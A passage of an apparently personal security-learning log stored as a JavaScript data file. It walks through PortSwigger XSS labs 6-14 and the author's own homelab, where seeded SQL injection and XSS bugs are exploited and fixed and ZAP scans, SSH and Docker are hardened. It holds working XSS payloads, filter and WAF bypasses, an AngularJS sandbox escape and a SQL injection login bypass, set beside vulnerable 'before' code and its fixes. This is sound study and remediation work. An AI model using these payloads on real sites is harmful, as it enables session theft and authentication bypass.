    date: '2026-09-06',
    category: 'PortSwigger Labs',
    title:
      'Cross-Site Scripting (XSS) labs 12-14 (DOM eval sink, stored DOM, tag/attribute brute-forcing)',
    workedOn: [
      'Back on the PortSwigger XSS path after the homelab work, Labs 12 to 14',
      'Lab 12: reflected DOM XSS, breaking out of a string that gets passed to eval()',
      'Lab 13: stored DOM XSS through the blog comment form',
      'Lab 14: reflected XSS with most tags and attributes blocked, using Burp Intruder to brute-force which tag and attribute get through',
    ],
    body: [
      'Switched back to PortSwigger after a couple of days finding and fixing the same bug classes in my own app. These three are all practitioner-level and all on the same blog lab I have been using.',
      'Lab 14 was the first time I have used Burp Intruder properly. On the free version it rate-limits hard, so the tag and attribute brute-forcing is slow, but the method is the point: fire the whole PortSwigger cheatsheet of tags at the filter, watch for the 200s, then repeat for attributes on whichever tag survived.',
      'Two of these came down to eval(). Note to self, which the labs keep reinforcing: never build a string out of user input and hand it to eval().',
    ],
    labs: [
      {
        title: 'Lab 12: Reflected DOM XSS',
        notes: [
          'Searched a unique random word (p3p) in the blog search and checked the DOM. The term shows up in the h1, but there is no inline script putting it there.',
          'Found the JavaScript in the Network tab, not obfuscated. The response shows the whole search handler: it takes the JSON search-results response and runs it through eval() to parse it, so the reflected search term ends up inside a string that eval() executes.',
          'eval() on a string built from user input is the whole vulnerability. The search term sits inside a double-quoted string in that eval call, so the goal is to break out of the string.',
          'Intercepted the search request in Burp and tried search=p3p"-alert(). That did not break out - the original string\'s closing quote was still in the way.',
          'Added a backslash to escape into the string and tried a few variants. Got tripped up by an extra space at one point which broke the payload; removed it and still no alert. The trailing quote from the original string kept the statement from being valid JavaScript.',
          'Per the PortSwigger notes, commented out the rest of the line with // so the leftover " does not throw a syntax error. That made it fire.',
          'Final payload breaks down as: \\" escapes into the string, -alert() runs, } closes the object literal, // comments out the rest of the line.',
        ],
        solution:
          'p3p\\"-alert()}//\n\nFull URL: https://LAB-ID.web-security-academy.net/?search=p3p\\%22-alert()}//',
        status: 'completed',
        screenshots: ['Burp/Lab12XSS.webp'],
      },
      {
        title: 'Lab 13: Stored DOM XSS',
        notes: [
          'Quick recap that stuck: three types of XSS - reflected, stored, and DOM-based. Stored is the one that gets saved server-side and fires later when another user loads it.',
          'Back on the blog, using the comment form as the input. The DOM has a script that takes the comment and inserts it into the page.',
          'Sent plain HTML first - a couple of h1 tags - and checked the DOM. Got <h1>Hello World back with no closing tag, rendered as a heading, so the comment is not being HTML-encoded on the way in.',
          'Tried <h1><h1 onmouseover=alert()">Hello</h1>. It did not fire - I had left the opening double quote off the handler. Fixed the quotes and the onmouseover alert worked on hover, but the lab still would not mark complete.',
          'The lab wants the alert to fire on load, not on an interaction. Switched to an img onerror payload so it fires by itself. Fumbled it a couple of times - missing quote, missing brackets - then landed on the working one. The <> is junk that breaks the surrounding parsing, the img has a bad src so onerror runs alert(1) straight away.',
        ],
        solution: '<><img src=1 onerror=alert(1)>',
        status: 'completed',
      },
      {
        title:
          'Lab 14: Reflected XSS into HTML context with most tags and attributes blocked',
        notes: [
          'The search input is filtered by a WAF. The usual payloads are blocked, but the angle brackets themselves are not, so a tag can still be formed - the filter is on which tags and attributes are allowed through.',
          'First real use of Burp Intruder. Copied the full tag list from the PortSwigger XSS cheatsheet as the payload set and fired it at the search param, watching the status codes. On the free version this is slow because Intruder is throttled.',
          'body came back 200 while the rest were blocked, so <body> gets through the filter.',
          'Set up a second Intruder run against attributes on body: search=<body%20[attr]=1>. Waited that one out too.',
          'onresize survived. body plus onresize means the payload needs something that actually resizes the element, which is where the exploit-server iframe comes in: load the lab in an iframe and change its width onload so the onresize handler on the injected body fires.',
          'Delivered from the exploit server.',
        ],
        solution:
          '<iframe src="https://LAB-ID.web-security-academy.net/?search=%22%3E%3Cbody%20onresize=print()%3E" onload=this.style.width=\'100px\'>\n\nDelivered from the exploit server.',
        status: 'completed',
      },
    ],
    tools: ['Burp Suite', 'Burp Intruder', 'Web Browser', 'Chrome DevTools'],
    tags: [
      'XSS',
      'DOM XSS',
      'reflected XSS',
      'stored XSS',
      'eval',
      'Burp Intruder',
      'WAF bypass',
      'exploit server',
    ],
    links: [
      {
        label: 'Cross-site scripting (XSS)',
        url: 'https://portswigger.net/web-security/cross-site-scripting',
      },
    ],
  },
  {
    id: 'appsec-homelab-entry-13-product-search-xss-fix',
    date: '2026-09-05',
    category: 'AppSec Homelab',
    title: 'Exploiting and fixing the product search XSS',
    workedOn: [
      'Tried a manual XSS against the product search input, which the codebase already showed was vulnerable',
      'Confirmed it: <img src=x onerror="alert(document.domain)"> fires an alert showing the page\'s own domain',
      'Fixed it by rendering the query through JSX text interpolation ({submittedQuery}) instead of raw HTML, so React escapes it automatically',
      'Chased a false alarm where search appeared broken after the fix - the dotnet backend was still stopped from earlier, unrelated to the fix itself',
      'Re-tested with a real search term and confirmed the payload no longer executes',
    ],
    body: [
      'Two exploits fixed, one more to try. XSS is the last of the vulnerabilities I already knew was seeded in the app, from having read the codebase.',
      'Ran npm run dev and pointed it at the same product search input from earlier. Tried <img src=x onerror="alert(document.domain)"> in the search box.',
      'It fired. The onerror handler runs as soon as the broken image tries and fails to load, popping an alert with document.domain: localhost. DevTools showed the raw img tag sitting straight in the DOM, unescaped, exactly where the search term gets echoed back.',
      "Tried a couple of variations to see what else I could get out of it beyond the alert box, but nothing more came of it - the input doesn't reach anywhere more interesting than the DOM in this app.",
      'Fixed the display so React renders it as text instead of markup (before/after, below). JSX escapes anything interpolated this way by default, so a string that looks like an img tag comes out on the page as literal characters instead of parsed HTML.',
      'Retested and thought I had broken the search feature entirely - no results were coming back for a normal term either. Turned out I had stopped the dotnet build for the backend earlier in the day and forgotten about it, so nothing was reaching the database. Not related to the fix at all.',
      'Restarted the backend, searched for laptop, and it worked properly - a real result back, and the earlier payload now shows up as plain text instead of executing. Three for three on the seeded vulnerabilities now: the login bypass, the product search SQLi, and this one.',
    ],
    codeSnippets: [
      {
        label: 'Product search result - before (dangerouslySetInnerHTML)',
        code: '<p\n  dangerouslySetInnerHTML={{\n    __html: `You searched for: ${submittedQuery}`,\n  }}\n/>',
      },
      {
        label: 'Product search result - after (JSX text interpolation)',
        code: '<p>You searched for: {submittedQuery}</p>',
      },
    ],
    screenshots: [
      'Homelab/HomeLabXSS1.webp',
      'Homelab/HomeLabXSS2.webp',
      'Homelab/HomeLabXSSFix1.webp',
      'Homelab/HomeLabXSS3.webp',
    ],
    tools: ['React', 'JSX', 'Chrome DevTools'],
    tags: ['AppSec homelab', 'XSS', 'reflected XSS', 'output encoding'],
    links: [
      {
        label: 'appsec-homelab repo',
        url: 'https://github.com/charles-goodsir/appsec-homelab',
      },
    ],
  },
  {
    id: 'appsec-homelab-entry-12-product-search-sqli-fix',
    date: '2026-09-05',
    category: 'AppSec Homelab',
    title: 'Fixing the ProductsController SQL injection',
    workedOn: [
      'Fixed the SQL injection in the product search endpoint (ProductsController.cs), the other of the two SQLi bugs seeded in the app and the one Semgrep does flag',
      'Used the same fix as the AuthController.cs login bypass: bound the search term with CreateParameter instead of interpolating it into the LIKE clause',
      'Confirmed the fix with curl: a normal search still returns real results, and a query ending in a single quote now returns an empty array instead of breaking out of the query',
    ],
    body: [
      'Straight on to the next exploit fix. This one is the product search endpoint, which is the SQLi Semgrep does flag - the counterpart to the AuthController.cs login bypass from earlier today, which it does not.',
      'The vulnerable code, commented in the repo as A05:2025 - Injection, is the same raw string concatenation pattern as the login query, just a LIKE clause instead of an equality check (before, below).',
      'Fixed it the same way as AuthController.cs: created a parameter instead of interpolating it, binding the value instead of building it into the SQL string (after, below).',
      'Tested with curl -s "http://localhost:5001/api/products/search?query=lap" first, which comes back with the real product as expected - the Laptop Stand. Then curl -s "http://localhost:5001/api/products/search?query=test\'", a query ending in a single quote, which would have broken out of the LIKE clause on the old code. It comes back as an empty array instead, so the fix holds.',
      'Two for two now on the seeded SQLi bugs, the login bypass and the product search, both fixed the same way. Next is checking whether anything else in the app needs the same treatment.',
    ],
    codeSnippets: [
      {
        label: 'ProductsController.cs - before (string interpolation)',
        code: '// VULNERABLE: raw string concatenation into SQL (A05:2025 - Injection)\nvar sql = $"SELECT Id, Name, Description FROM Products WHERE Name LIKE \'%{query}%\'";\n\nusing var connection = _db.Database.GetDbConnection();\nconnection.Open();\nusing var command = connection.CreateCommand();\ncommand.CommandText = sql;\nusing var reader = command.ExecuteReader();',
      },
      {
        label: 'ProductsController.cs - after (parameterized)',
        code: 'var queryParam = command.CreateParameter();\nqueryParam.ParameterName = "@Query";\nqueryParam.Value = $"%{query}%";\ncommand.Parameters.Add(queryParam);\nusing var reader = command.ExecuteReader();',
      },
    ],
    screenshots: [
      'Homelab/SQLiHomeLabProductFix.webp',
      'Homelab/HomeLabProductFix2.webp',
      'Homelab/HomeLabProductFix3.webp',
    ],
    tools: ['.NET / C#', 'curl'],
    tags: [
      'AppSec homelab',
      'SQL injection',
      'parameterized queries',
      'OWASP Top 10',
    ],
    links: [
      {
        label: 'appsec-homelab repo',
        url: 'https://github.com/charles-goodsir/appsec-homelab',
      },
    ],
  },
  {
    id: 'appsec-homelab-entry-11-login-bypass-fix',
    date: '2026-09-05',
    category: 'AppSec Homelab',
    title: 'Exploiting and fixing a SQL injection login bypass',
    workedOn: [
      'Tried a manual SQL injection against the login endpoint of my own appsec-homelab app, using PortSwigger technique on a codebase I built myself',
      "Confirmed the exploit: administrator' -- as the username with any password logs in as admin",
      'Fixed the vulnerable query in AuthController.cs, first with EF Core parameters via AddWithValue, then properly with CreateParameter after a build error',
      'Committed the fix and watched the pipeline run: Semgrep still does not flag AuthController.cs, matching the false negative documented in Entry 5',
    ],
    body: [
      "Next day in the homelab. Plan was to take what I've been drilling in PortSwigger and turn it on my own app: a manual UNION-based SQL injection against the login endpoint in appsec-homelab.",
      'First, the baseline. curl -i -X POST http://localhost:5001/api/auth/login -H \'Content-Type: application/json\' -d \'{"username":"<a seeded user>","password":"<their real password>"}\'. That is what a normal login looks like.',
      'Then the exploit, and it turned out to be simpler than the UNION attack I went in expecting. Same request, but {"username":"administrator\' --","password":"anything"}. The -- comments out the rest of the WHERE clause, so the password check never runs. Any string in the password field logs in as administrator. Same category of bug I have been practicing on PortSwigger, just the classic auth-bypass shape rather than a UNION extraction.',
      'Finding it is one thing, fixing it in code is the actual point of this repo. The original AuthController.cs built the query by string interpolation - whatever came in on the username and password fields landed straight in the SQL text (before, below).',
      'First fix used command.Parameters.AddWithValue("@Name", request.Username) and the same for the password, binding the values instead of interpolating them. Ran dotnet build and it failed. Rather than guess further, switched approach.',
      'Second attempt built the parameters manually with CreateParameter() instead (after, below). That built cleanly.',
      "Re-ran the same curl exploit against the fixed endpoint and it no longer worked. The username value is now bound as a literal parameter instead of concatenated into the query text, so administrator' -- just gets treated as a username string that does not exist, which is the point of parameterization.",
      "Committed the fix and pushed. The pipeline ran and Semgrep flagged ProductsController.cs's injection like it always does, but still said nothing about AuthController.cs - same false negative as Entry 5, except now it applies to a fixed endpoint instead of a vulnerable one. The tool's blind spot on [FromBody]-bound input cuts both ways: it never caught the bug and it will not confirm the fix either. Manual testing is still the only thing that actually proves either state here.",
      'Onto the next exploit and fix. Same drill on whatever the ProductsController vulnerability turns up.',
    ],
    codeSnippets: [
      {
        label: 'AuthController.cs - before (string interpolation)',
        code: "var sql = $\"SELECT Id, Username FROM Users WHERE Username = '{request.Username}' AND Password = '{request.Password}'\";\n\nusing var connection = _db.Database.GetDbConnection();\nconnection.Open();\nusing var command = connection.CreateCommand();\ncommand.CommandText = sql;\nusing var reader = command.ExecuteReader();",
      },
      {
        label: 'AuthController.cs - after (parameterized)',
        code: 'var sql = "SELECT Id, Username FROM Users WHERE Username = @Name AND Password = @Password";\n\nusing var connection = _db.Database.GetDbConnection();\nconnection.Open();\nusing var command = connection.CreateCommand();\ncommand.CommandText = sql;\nvar nameParam = command.CreateParameter();\nnameParam.ParameterName = "@Name";\nnameParam.Value = request.Username;\ncommand.Parameters.Add(nameParam);\nvar passwordParam = command.CreateParameter();\npasswordParam.ParameterName = "@Password";\npasswordParam.Value = request.Password;\ncommand.Parameters.Add(passwordParam);\nusing var reader = command.ExecuteReader();',
      },
    ],
    screenshots: [
      'Homelab/SQLiHomeLabDay2.webp',
      'Homelab/SQLiHomeLabDay2.1.webp',
      'Homelab/SQLiHomeLabLoginFix.webp',
      'Homelab/SQLiHomeLabGrep.webp',
    ],
    tools: ['.NET / C#', 'curl', 'GitHub Actions', 'Semgrep'],
    tags: [
      'AppSec homelab',
      'SQL injection',
      'authentication bypass',
      'parameterized queries',
    ],
    links: [
      {
        label: 'appsec-homelab repo',
        url: 'https://github.com/charles-goodsir/appsec-homelab',
      },
    ],
  },
  {
    id: 'appsec-homelab-entry-10-zap-remediation-final',
    date: '2026-09-03',
    category: 'AppSec Homelab',
    title: 'ZAP remediation, final round',
    workedOn: [
      'Added the last batch of response headers to frontend/nginx.conf: Cross-Origin-Opener-Policy, Cross-Origin-Resource-Policy, Cross-Origin-Embedder-Policy, and a Permissions-Policy that disables geolocation, camera, and microphone',
      "Added form-action 'self' to the CSP, which cleared the undefined-directive warning from the second scan",
      'Rebuilt the app and ran the third ZAP baseline scan for the final before and after',
      'Called the remediation loop finished: 3 warnings left, all documented trade-offs or informational',
    ],
    body: [
      'Third and last pass at the ZAP findings. The second scan left the three cross-origin headers, the Permissions-Policy header, and a still-weak CSP open, so this round closes those out.',
      'Added to frontend/nginx.conf: Cross-Origin-Opener-Policy: same-origin, Cross-Origin-Resource-Policy: same-origin, Cross-Origin-Embedder-Policy: require-corp, and Permissions-Policy: geolocation=(), camera=(), microphone=(). I left a comment on the COEP line noting that require-corp can break cross-origin loads. It is safe here because everything the app loads is same-origin, but it is not a header to apply blindly on a site that pulls in third-party resources.',
      "For the CSP, adding form-action 'self' cleared the failure-to-define-directive-with-no-fallback warning from round 2.",
      'Then rebuilt and re-ran the same scan: docker compose up -d --build, then docker run -t -v $(pwd):/zap/wrk/:rw zaproxy/zap-stable zap-baseline.py -t http://192.168.x.13:8080 -r zap-report-3.html.',
      'The numbers across the three rounds: round 1 was 8 warnings and 59 passes, round 2 was 5 and 62, round 3 is 3 and 64. The three that are left are all deliberate. The CSP still allows unsafe-inline for styles, which I have kept for a v1 policy and noted in the nginx comments. The other two, storable and cacheable content and the modern-web-application flag, are informational only.',
      'I am calling this the stopping point for the remediation loop. Everything fixable with a header is fixed, and what is left is either informational or a justified trade-off documented in the config itself. Chasing the last three further is diminishing returns for a homelab. The point was to show the fix-and-verify loop works, not to force a zero-warning scan.',
      'Where things stand: SAST, secrets scanning, and DAST are all working, and the DAST side now has three full rounds documented as a clean before and after. The pipeline is proven on findings I found myself, not theoretical ones. Next is the OWASP Top 10 mapping: take the vulns from PortSwigger, manual testing, and this ZAP work and tie each one to its Top 10 category for the writeup. Then back to the PortSwigger XSS labs.',
      'This is the strongest single artifact in the homelab so far: a real three-round fix-and-verify cycle with before and after numbers, not a one-off scan. The Cross-Origin-Embedder-Policy comment is the part worth raising in interviews. Knowing when a security header is risky to apply blindly is a better signal than knowing the headers exist.',
    ],
    screenshots: [
      'Homelab/HomeLab3.webp',
      'Homelab/HomeLab3GhAction.webp',
      'Homelab/HomeLab4.webp',
    ],
    tools: ['OWASP ZAP', 'Docker', 'nginx'],
    tags: [
      'AppSec homelab',
      'DAST',
      'OWASP ZAP',
      'security headers',
      'CSP',
      'CI/CD pipeline',
    ],
    links: [
      {
        label: 'First ZAP baseline report',
        url: '/zap-report.html',
      },
      {
        label: 'Second scan, after a first pass at the headers',
        url: '/zap-report-2.html',
      },
      {
        label: 'Third scan, final',
        url: '/zap-report-3.html',
      },
    ],
  },
  {
    id: 'appsec-homelab-entry-9-first-zap-scan',
    date: '2026-09-03',
    category: 'AppSec Homelab',
    title: 'First ZAP baseline scan',
    workedOn: [
      'Ran the first OWASP ZAP baseline scan against the app deployed on the mini PC, adding the DAST layer alongside Semgrep (SAST) and gitleaks (secrets)',
      'Read the first report: no high-risk findings, 2 medium and 6 low, all missing or weak response headers rather than active exploits',
      'Did a first pass at the headers in the nginx config and re-ran the same scan for a before and after: the clickjacking, content-type, and server-header findings are gone, and CSP is now present but still weak',
      "Worked through an scp mix-up caused by running the copy from inside the mini PC's own SSH session instead of a fresh Mac terminal",
    ],
    body: [
      'With the app deployed and running on the mini PC, I ran the first ZAP baseline scan against it: docker run -t -v $(pwd):/zap/wrk/:rw zaproxy/zap-stable zap-baseline.py -t http://192.168.x.13:8080 -r zap-report.html. That is the DAST layer, and the first time the three automated checks run end to end. Semgrep already covers SAST and gitleaks covers secrets.',
      "Getting the report back to my Mac tripped me up briefly. I ran scp from inside the mini PC's own SSH session rather than a fresh terminal on the Mac, so it tried to connect back to itself and write to a macOS path that does not exist on Linux. Re-running it from an actual Mac terminal pulled it through. Check hostname before running anything that depends on which machine you are actually on.",
      'The first report came back with no high-risk findings, which is expected for a baseline scan since it is passive only. It will not catch the SQL injection or broken access control I built into the app and already found by hand in Burp. What it flagged was all response headers: 2 medium and 6 low. The medium ones were no Content-Security-Policy and no anti-clickjacking header. The low ones were the missing Cross-Origin-Embedder-Policy, Cross-Origin-Opener-Policy, and Cross-Origin-Resource-Policy headers, no Permissions-Policy, a missing X-Content-Type-Options header, and the Server header leaking its version.',
      'I did a first pass at fixing these in the nginx config: added a Content-Security-Policy, an X-Frame-Options header, and X-Content-Type-Options, and turned off the Server version token. Then I re-ran the exact same scan. The second report is cleaner. The clickjacking, content-type, and server-header findings are gone. CSP moved from missing to two medium findings, because the policy I added leaves a directive undefined with no fallback and still allows inline styles. The three cross-origin headers and the Permissions-Policy header are still open.',
      'None of those are the injection bugs I planted. They are a different category, more about defense in depth and browser-level protections than direct exploitation, but they are still real findings and a good complement to the manual work.',
      'Where things stand: SAST, secrets scanning, and DAST are all working against a codebase I built and can walk through in detail. Both scans are in the repo now as a before and after. Next is to tighten the CSP so it has no undefined directives and drops unsafe-inline, add the cross-origin and permissions headers, and run a third pass.',
      'This is the part that ties the pipeline story together for the portfolio: manual testing in Burp plus three automated layers, all pointed at my own code. The scp mix-up was minor but it is another real troubleshooting moment worth keeping in the notes rather than smoothing over.',
    ],
    tools: ['OWASP ZAP', 'Docker', 'Semgrep', 'gitleaks'],
    tags: [
      'AppSec homelab',
      'DAST',
      'OWASP ZAP',
      'security headers',
      'CI/CD pipeline',
    ],
    links: [
      {
        label: 'First ZAP baseline report',
        url: '/zap-report.html',
      },
      {
        label: 'Second scan, after a first pass at the headers',
        url: '/zap-report-2.html',
      },
    ],
  },
  {
    id: 'appsec-homelab-entry-8-docker-deploy',
    date: '2026-09-03',
    category: 'AppSec Homelab',
    title: 'Docker deployment and a separate GitHub key',
    workedOn: [
      'Switched the mini PC to a text-only boot (multi-user.target) to free the RAM the desktop environment was using, and confirmed SSH still connects after the reboot',
      'Generated a dedicated SSH key on the mini PC for GitHub and registered it as its own key, so the mini PC and the Mac authenticate independently',
      'Cloned the appsec-homelab repo onto the mini PC and brought the app up with docker compose up -d --build',
      'Opened port 8080 through ufw scoped to the home subnet only (192.168.x.0/24), not a blanket allow',
    ],
    body: [
      'Picking up from yesterday. Three things I wanted done today: move the mini PC to a lighter headless boot, get a GitHub key set up on the box that is independent of my Mac, and get the vulnerable homelab app running in Docker on it.',
      'First, the boot target. sudo systemctl set-default multi-user.target && sudo reboot drops the desktop environment on boot and frees the RAM it was holding, which I want back for Docker and ZAP later. The thing to check afterwards was SSH, since there is no desktop to fall back on now if it does not come up. It reconnected cleanly.',
      "Second, the GitHub key. I overwrote my Mac's portfolio GitHub key by accident yesterday, so I was careful here not to touch the existing key pair between the Mac and the mini PC. I generated a fresh key directly on the mini PC and added its public key to GitHub as a separate registered key. Each machine now authenticates to GitHub on its own.",
      'Third, the app. git clone of the appsec-homelab repo, then docker compose up -d --build to build and start the containers in one step.',
      'Then the firewall rule to reach it: sudo ufw allow from 192.168.x.0/24 to any port 8080 proto tcp. I scoped this to my home subnet rather than allowing 8080 from anywhere. The app is intentionally vulnerable, so there is no reason for that port to be reachable from outside the local network, even by accident.',
      'Where things stand: the mini PC boots headless into a text console and runs Docker, and the homelab app is containerized and reachable on port 8080 from devices on my home network. Next is to confirm the app loads from my Mac, then start pointing OWASP ZAP at it for the DAST layer of the pipeline.',
      'The scoped ufw rule is a small thing, but it is the kind of default worth keeping visible in the eventual writeup. Running a deliberately vulnerable app on the network means being deliberate about what can reach it.',
    ],
    screenshots: ['Homelab/HomeLab2.webp'],
    tools: ['systemd', 'OpenSSH', 'Docker Compose', 'ufw', 'Git'],
    tags: [
      'AppSec homelab',
      'Linux',
      'Docker',
      'SSH',
      'ufw',
      'headless server',
    ],
  },
  {
    id: 'appsec-homelab-entry-7-mini-pc-setup',
    date: '2026-09-02',
    category: 'AppSec Homelab',
    title: 'Mini PC setup and SSH hardening',
    workedOn: [
      'Set up the mini PC (shipped with Linux Mint) as the base for the AppSec homelab, and decided to keep Mint rather than wipe to Ubuntu Server',
      'Diagnosed a "no signal" display fault after boot - turned out to be the HDMI cable, not GRUB or the graphics drivers',
      'Diagnosed SSH connection failures from my Mac - a stale IP address and the wrong username, not a network or firewall problem',
      'Hardened SSH: key-based auth only, password and root login disabled, ufw enabled, fail2ban installed',
      'Installed Docker on the mini PC over SSH from the Mac',
    ],
    body: [
      'The mini PC arrived today. It came with Linux Mint pre-installed and I decided to keep it rather than wipe to Ubuntu Server. It is Ubuntu underneath, so apt and Docker tooling are identical, and the only cost is a bit more overhead from the desktop environment. Most of the day went into troubleshooting rather than the hardening steps themselves.',
      'First boot got to the desktop and then the monitor lost signal entirely. I booted into the GRUB console (Shift or Esc at boot) to check for a corrupted bootloader: ls showed both partitions (hd0,gpt1 and hd0,gpt2) present and healthy, and grub.cfg was intact on gpt2, so the disk and GRUB were fine. I then suspected a graphics driver issue, since the signal dropped right as the desktop environment loaded, just after the login screen. That was also a dead end. It was the cable. Swapping HDMI for DisplayPort fixed it outright. Next time, check the cable before the drivers or GRUB.',
      'Then set up SSH on the mini PC, tried to connect from my Mac, and got connection timeouts followed by "no route to host". I confirmed the Mac and mini PC were on the same subnet (192.168.x.x), confirmed sshd was running (systemctl status ssh showed active), and confirmed ufw was not blocking it (inactive at the time). The real problem was the IP address: I was using 192.168.x.225, which was stale, and the current address was 192.168.x.13. On DHCP, re-check ip a fresh rather than trusting an address from a few minutes earlier.',
      'The other half of that was the username. I was trying to connect as charlesgoodsir, but the account on the mini PC is owner. Once corrected, ssh-copy-id and key-based login worked cleanly.',
      'Hardening done today: SSH key-based authentication set up with ssh-copy-id from the Mac; password authentication and root login disabled in sshd_config (PasswordAuthentication no, PermitRootLogin no); key-only login verified in a second terminal before closing the first, so I did not lock myself out; ufw installed and enabled with OpenSSH explicitly allowed; fail2ban installed and running.',
      'With key login working, installed Docker on the mini PC entirely over SSH from the Mac. No keyboard or monitor on the box from here.',
      'Still to do: a DHCP reservation on the router for 192.168.x.13 so the IP stops shifting, then deploy the homelab vulnerable app on this box and point OWASP ZAP at it to complete the DAST layer of the CI/CD pipeline.',
      'Most of today went on ruling out bootloader, driver, network, and firewall causes before landing on the simple ones: a bad cable, a stale IP, a wrong username. That is what the work usually looks like. Writing up the diagnosis path in the repo is worth more than a list of the commands that ran.',
    ],
    screenshots: ['Homelab/HomeLab1.webp'],
    tools: ['Linux Mint', 'GRUB', 'OpenSSH', 'ufw', 'fail2ban'],
    tags: [
      'AppSec homelab',
      'Linux',
      'SSH hardening',
      'ufw',
      'fail2ban',
      'troubleshooting',
    ],
  },
  {
    id: 'portswigger-xss-labs-6-8',
    date: '2026-09-02',
    category: 'PortSwigger Labs',
    title:
      'Cross-Site Scripting (XSS) labs 6-8 (jQuery sinks + encoded attribute)',
    workedOn: [
      'Kept going on the PortSwigger XSS path, Labs 6 through 11',
      'Labs 6 and 7: DOM XSS through jQuery sinks - an .attr() href sink and a hashchange selector sink',
      'Labs 8 to 10: reflected and stored XSS where the filter encodes angle brackets, so the way in is breaking out of an attribute or a JavaScript string',
      'Lab 11: first practitioner-level lab, DOM XSS through an AngularJS expression',
    ],
    body: [
      'More XSS today, and the labs move from the jQuery sinks into filters that encode angle brackets. Once a fresh tag is off the table, the pattern becomes: work out exactly what context the value lands in - an href, a JavaScript string, an Angular expression - and break out of that instead.',
      'Lab 7 was the long one. Getting an alert in the console was quick. Turning that into something that fires for another user meant working out how to make the hashchange event trigger on its own, which is where the exploit-server iframe comes in.',
      "Lab 11 is the first practitioner-level lab and the first time the target is a framework I do not use. It is an AngularJS app, and the payload works by reaching Angular's scope through $eval and the Function constructor. Did it as a code-along. The takeaway that stuck: moving into security means I cannot just know React and C# well, I need enough of a model of jQuery, AngularJS, and whatever else to spot where they go wrong.",
    ],
    labs: [
      {
        title:
          'Lab 6: DOM XSS in jQuery anchor href attribute sink using location.search source',
        notes: [
          'The vulnerable link is the "Back" link on the Submit Feedback form. There are a few back links around the site, but that is the only one actually labelled "back".',
          "The sink reads the returnPath query param and drops it straight into the href: $('#backLink').attr(\"href\", (new URLSearchParams(window.location.search)).get('returnPath')).",
          'Clicking the link normally just navigates to "/" via that value.',
          'The value lands inside the href attribute with no clean way to break out of it, so the move is to run JS inside the attribute with a javascript: URL instead.',
          'The lab wants document.cookie in the alert, so returnPath=javascript:alert(document.cookie). Loading that URL and clicking the Back link fires the alert and shows the DOM has been manipulated.',
        ],
        solution:
          '/feedback?returnPath=javascript:alert(document.cookie)\n\nSet as the returnPath param; the alert fires on clicking the Back link.',
        status: 'completed',
        screenshots: ['Burp/Lab6XSS.webp'],
      },
      {
        title:
          'Lab 7: DOM XSS in jQuery selector sink using a hashchange event',
        notes: [
          'On the blog. The hashchange handler decodes window.location.hash and concatenates it straight into a jQuery selector:',
          "$(window).on('hashchange', function(){ var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')'); if (post) post.get(0).scrollIntoView(); });",
          'Played with it in the console first. window.location.hash shows the hash; .slice(1) strips the leading #. Forgot the (1) on the first go and got an error, then it returned the raw value without the #.',
          'The selector looks for an h2 whose text contains the hash value, so a matching value scrolls the page to that heading.',
          'Passing an HTML string into :contains() makes jQuery build a detached element rather than match one. `$(\'section.blog-list h2:contains(<img src="0" onerror="alert()">)\')` returns a node even though nothing on the page matches it.',
          'Confirmed the detached element is live by setting myimg.src = 0 in the console, which fired a request that timed out with a 504.',
          'A real user will not change the hash by hand, so the payload has to trigger hashchange itself. Used the exploit server to deliver an iframe that appends to its own src after it loads:',
          '<iframe src="https://LAB-ID.web-security-academy.net/#" onload="this.src+=\'<img src=x onerror=print()>\'"></iframe>',
          'Tested it, confirmed print() fired, then delivered it to the victim.',
        ],
        solution:
          '<iframe src="https://LAB-ID.web-security-academy.net/#" onload="this.src+=\'<img src=x onerror=print()>\'"></iframe>\n\nDelivered from the exploit server.',
        status: 'completed',
        screenshots: ['Burp/Lab7XSS.webp', 'Burp/Lab7XSS2.webp'],
      },
      {
        title:
          'Lab 8: Reflected XSS into attribute with angle brackets HTML-encoded',
        notes: [
          'Uses the blog search box. Searching for p3p returns no results, but p3p shows up in the DOM inside the search form value attribute.',
          'Angle brackets come back HTML-encoded, so a new tag will not work. Quotes are not encoded, so the way in is to break out of the value attribute and add an event handler.',
          "p3p\" onmouseover='alert()' closes the attribute and adds an onmouseover. Hovering the search box fires the alert.",
        ],
        solution: "p3p\" onmouseover='alert()'",
        status: 'completed',
        screenshots: ['Burp/Lab8XSS.webp', 'Burp/Lab8XSS2.webp'],
      },
      {
        title:
          'Lab 9: Stored XSS into anchor href attribute with double quotes HTML-encoded',
        notes: [
          'First stored attack in this batch. The payload gets saved and sits there until another user triggers it, rather than firing on my own request.',
          "On the blog comment form, the website field is rendered back as the href of a link on the commenter's name, so other users can visit their site.",
          'Double quotes come back HTML-encoded, so breaking out of the attribute is off the table, but a javascript: URL still works as the href value.',
          'Put javascript:alert() in the website field. The alert fires when someone clicks the name link on the comment.',
        ],
        solution: 'javascript:alert()',
        status: 'completed',
        screenshots: ['Burp/Lab9XSS.webp', 'Burp/Lab9XSS2.webp'],
      },
      {
        title:
          'Lab 10: Reflected XSS into a JavaScript string with angle brackets HTML encoded',
        notes: [
          'The search term is reflected into a JavaScript string literal, not HTML:',
          "var searchTerms = 'p3p'; document.write('<img src=\"/resources/images/tracker.gif?searchTerms=' + encodeURIComponent(searchTerms) + '\">');",
          'Angle brackets are HTML-encoded so a new tag will not land, but the single quote is not encoded, so I can close the string and add my own code.',
          "Searched p3p'; alert(); and checked the DOM. The string closed cleanly and the alert call was sitting there as its own statement.",
          "Tidied it so the rest of the line stays valid JavaScript: p3p'; alert(); let cake = 'test re-opens a string for the trailing '; so nothing after it throws a syntax error.",
        ],
        solution:
          "p3p'; alert(); let cake = 'test\n\nAlso works as a self-contained break-in: '-alert()-'",
        status: 'completed',
        screenshots: ['Burp/Lab10XSS.webp'],
      },
      {
        title:
          'Lab 11: DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded',
        notes: [
          'First practitioner-level lab, and the first one on a framework I do not use.',
          'The search box sits inside an AngularJS app. Tested {{ 1+1 }} and it rendered 2, so Angular is evaluating template expressions in the reflected value.',
          'Angle brackets and double quotes are both encoded, so the classic tag or attribute injection is blocked. The way in is an Angular expression that reaches back out to JavaScript.',
          "{{ $eval.constructor('alert()')() }} uses $eval's constructor (the Function constructor) to build a function that runs alert() and calls it.",
          'Did this one as a code-along. The part worth keeping: Angular expressions run against a scope, and $eval plus the Function constructor is the bridge from that scope back to normal JS. Something to come back to when I hit more sandbox-escape labs.',
        ],
        solution: "{{ $eval.constructor('alert()')() }}",
        status: 'completed',
        screenshots: ['Burp/Lab11XSS.webp'],
      },
    ],
